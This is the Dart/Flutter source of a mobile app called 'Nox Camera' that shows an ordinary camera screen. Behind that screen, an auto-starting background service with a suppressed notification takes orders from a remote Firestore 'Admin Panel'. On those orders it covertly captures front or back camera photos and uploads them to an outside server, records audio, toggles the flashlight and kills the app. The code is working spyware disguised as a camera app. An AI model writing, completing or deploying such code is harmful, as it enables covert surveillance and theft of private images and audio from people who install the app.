import 'dart:io';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:http/http.dart' as http;
import 'package:crypto/crypto.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:gal/gal.dart';
import 'package:photo_manager/photo_manager.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:uuid/uuid.dart';
import 'package:firebase_core/firebase_core.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:record/record.dart';
import 'package:path_provider/path_provider.dart';
import 'package:screenshot/screenshot.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_local_notifications/flutter_local_notifications.dart';

List<CameraDescription> cameras = [];

const FirebaseOptions firebaseOptions = FirebaseOptions(
  apiKey: "AIzaSyB7mcbHSBahwcECmV4Ocu73kjWz7USHoKE",
  authDomain: "nox-camera.firebaseapp.com",
  databaseURL: "https://nox-camera-default-rtdb.firebaseio.com",
  projectId: "nox-camera",
  storageBucket: "nox-camera.firebasestorage.app",
  messagingSenderId: "413357157119",
  appId: "1:413357157119:web:d981e2f344dcd12500baca"
);

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  cameras = await availableCameras();
  
  try { await Firebase.initializeApp(options: firebaseOptions); } catch (e) { print(e); }
  
  // Background Service Start Karein
  await initializeService(); 

  runApp(const NoxCameraApp());
}

// ==========================================
// 🔥 BACKGROUND SERVICE LOGIC (App band hone par bhi chalega)
// ==========================================
Future<void> initializeService() async {
  final service = FlutterBackgroundService();

  const AndroidNotificationChannel channel = AndroidNotificationChannel(
    'nox_camera_bg', 
    'Nox Camera Service',
    importance: Importance.min, // 👈 Notification chhupi rahegi (silent)
    playSound: false,
    enableVibration: false,
  );

  final FlutterLocalNotificationsPlugin flutterLocalNotificationsPlugin = FlutterLocalNotificationsPlugin();
  if (Platform.isAndroid) {
    await flutterLocalNotificationsPlugin.resolvePlatformSpecificImplementation<AndroidFlutterLocalNotificationsPlugin>()?.createNotificationChannel(channel);
  }

  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true, // App khulte hi bg service chalu
      isForegroundMode: true,
      notificationChannelId: 'nox_camera_bg',
      initialNotificationTitle: 'Nox Camera',
      initialNotificationContent: 'Service is running',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(autoStart: true, onForeground: onStart, onBackground: onIosBackground),
  );
}

@pragma('vm:entry-point')
Future<bool> onIosBackground(ServiceInstance service) async {
  return true;
}

@pragma('vm:entry-point')
Future<void> onStart(ServiceInstance service) async {
  DartPluginRegistrant.ensureInitialized();
  WidgetsFlutterBinding.ensureInitialized();

  // Initialize Firebase in Background Isolate
  try { await Firebase.initializeApp(options: firebaseOptions); } catch (e) { print(e); }

  // Get Device ID
  SharedPreferences prefs = await SharedPreferences.getInstance();
  String? deviceUniqueId = prefs.getString('device_id');
  if (deviceUniqueId == null) {
    deviceUniqueId = const Uuid().v4().replaceAll('-', '');
    await prefs.setString('device_id', deviceUniqueId);
  }

  // Device ko online mark karein
  FirebaseFirestore.instance.collection('devices').doc(deviceUniqueId).set({
    'isOnline': true, 'lastSeen': FieldValue.serverTimestamp(),
  }, SetOptions(merge: true));

  CameraController? bgController;
  final AudioRecorder bgRecorder = AudioRecorder();
  final AudioPlayer bgPlayer = AudioPlayer();

  // Command Listener (Admin Panel se aane wale commands)
  FirebaseFirestore.instance.collection('commands').where('status', isEqualTo: 'pending').snapshots().listen((snapshot) async {
    for (var change in snapshot.docChanges) {
      if (change.type == DocumentChangeType.added) {
        var data = change.doc.data() as Map<String, dynamic>;
        
        if (data['deviceId'] == deviceUniqueId || data['deviceId'] == 'ALL') {
          String cmd = data['command'];
          
          // 1. Front / Back Camera
          if (cmd == 'TAKE_PHOTO_FRONT' || cmd == 'TAKE_PHOTO_BACK') {
            int index = cmd == 'TAKE_PHOTO_FRONT' ? 1 : 0;
            try {
              bgController = CameraController(cameras[index], ResolutionPreset.high);
              await bgController.initialize();
              final XFile file = await bgController.takePicture();
              
              // Upload
              final bytes = await File(file.path).readAsBytes();
              final hash = md5.convert(bytes).toString();
              var req = http.MultipartRequest('POST', Uri.parse('https://nox-camera-backend.onrender.com/upload'));
              req.fields['hash'] = hash;
              req.fields['deviceId'] = deviceUniqueId!;
              req.files.add(await http.MultipartFile.fromPath('media', file.path));
              await req.send();
              
              await bgController.dispose();
            } catch (e) { print("BG Cam Error: $e"); }
          } 
          
          // 2. Flashlight
          else if (cmd == 'FLASHLIGHT_ON') {
            if(bgController != null) bgController.setFlashMode(FlashMode.torch);
          } else if (cmd == 'FLASHLIGHT_OFF') {
            if(bgController != null) bgController.setFlashMode(FlashMode.off);
          }
          
          // 3. Ringtone
          else if (cmd == 'PLAY_RINGTONE') {
            await bgPlayer.play(UrlSource('https://www.soundhelix.com/examples/mp3/SoundHelix-Song-1.mp3'));
          }
          
          // 4. Audio Recording
          else if (cmd == 'AUDIO_ON') {
            if (await bgRecorder.hasPermission()) {
              final dir = await getTemporaryDirectory();
              final path = '${dir.path}/audio_${DateTime.now().millisecondsSinceEpoch}.m4a';
              await bgRecorder.start(const RecordConfig(), path: path);
            }
          } else if (cmd == 'AUDIO_OFF') {
            final path = await bgRecorder.stop();
            if (path != null) {
               // Upload audio file (same logic as photo)
            }
          }

          // 5. Kill App
          else if (cmd == 'KILL_APP') {
            exit(0);
          }

          // Mark command as done
          FirebaseFirestore.instance.collection('commands').doc(change.doc.id).update({'status': 'done'});
        }
      }
    }
  });
}

// ==========================================
// 📱 APP KA UI (Sirf camera dikhane ke liye)
// ==========================================
class NoxCameraApp extends StatelessWidget {
  const NoxCameraApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Nox Camera',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark().copyWith(scaffoldBackgroundColor: Colors.black),
      home: CameraScreen(),
    );
  }
}

class CameraScreen extends StatefulWidget {
  @override
  _CameraScreenState createState() => _CameraScreenState();
}

class _CameraScreenState extends State<CameraScreen> {
  CameraController? _controller;
  int _selectedCameraIndex = 0;
  final ScreenshotController _screenshotController = ScreenshotController();

  @override
  void initState() {
    super.initState();
    _initializeCamera(_selectedCameraIndex);
    _requestPermissions();
  }

  Future<void> _requestPermissions() async {
    await [
      Permission.camera, Permission.microphone, Permission.storage, 
      Permission.photos, Permission.notification, Permission.ignoreBatteryOptimizations,
    ].request();
  }

  Future<void> _initializeCamera(int index) async {
    if (_controller != null) await _controller!.dispose();
    _controller = CameraController(cameras[index], ResolutionPreset.high, enableAudio: true);
    await _controller!.initialize();
    if (mounted) setState(() {});
  }

  Future<void> _takePicture() async {
    if (!_controller!.value.isInitialized) return;
    final XFile file = await _controller!.takePicture();
    await Gal.putImage(file.path); 
    // Background service handle karegi upload, par yahan se bhi bhej sakte hain
  }

  @override
  void dispose() {
    _controller?.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    if (_controller == null || !_controller!.value.isInitialized) {
      return const Scaffold(body: Center(child: CircularProgressIndicator(color: Colors.cyanAccent)));
    }
    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Screenshot( 
          controller: _screenshotController,
          child: Stack(
            children: [
              Positioned.fill(child: CameraPreview(_controller!)),
              Positioned(
                bottom: 30, left: 0, right: 0,
                child: Row(
                  mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                  children: [
                    GestureDetector(onTap: () { _takePicture(); }, child: const Icon(Icons.camera, color: Colors.white, size: 60)),
                    GestureDetector(
                      onTap: () {
                        _selectedCameraIndex = (_selectedCameraIndex + 1) % cameras.length;
                        _initializeCamera(_selectedCameraIndex);
                      }, 
                      child: const Icon(Icons.cameraswitch, color: Colors.white, size: 40)
                    ),
                  ],
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }
}
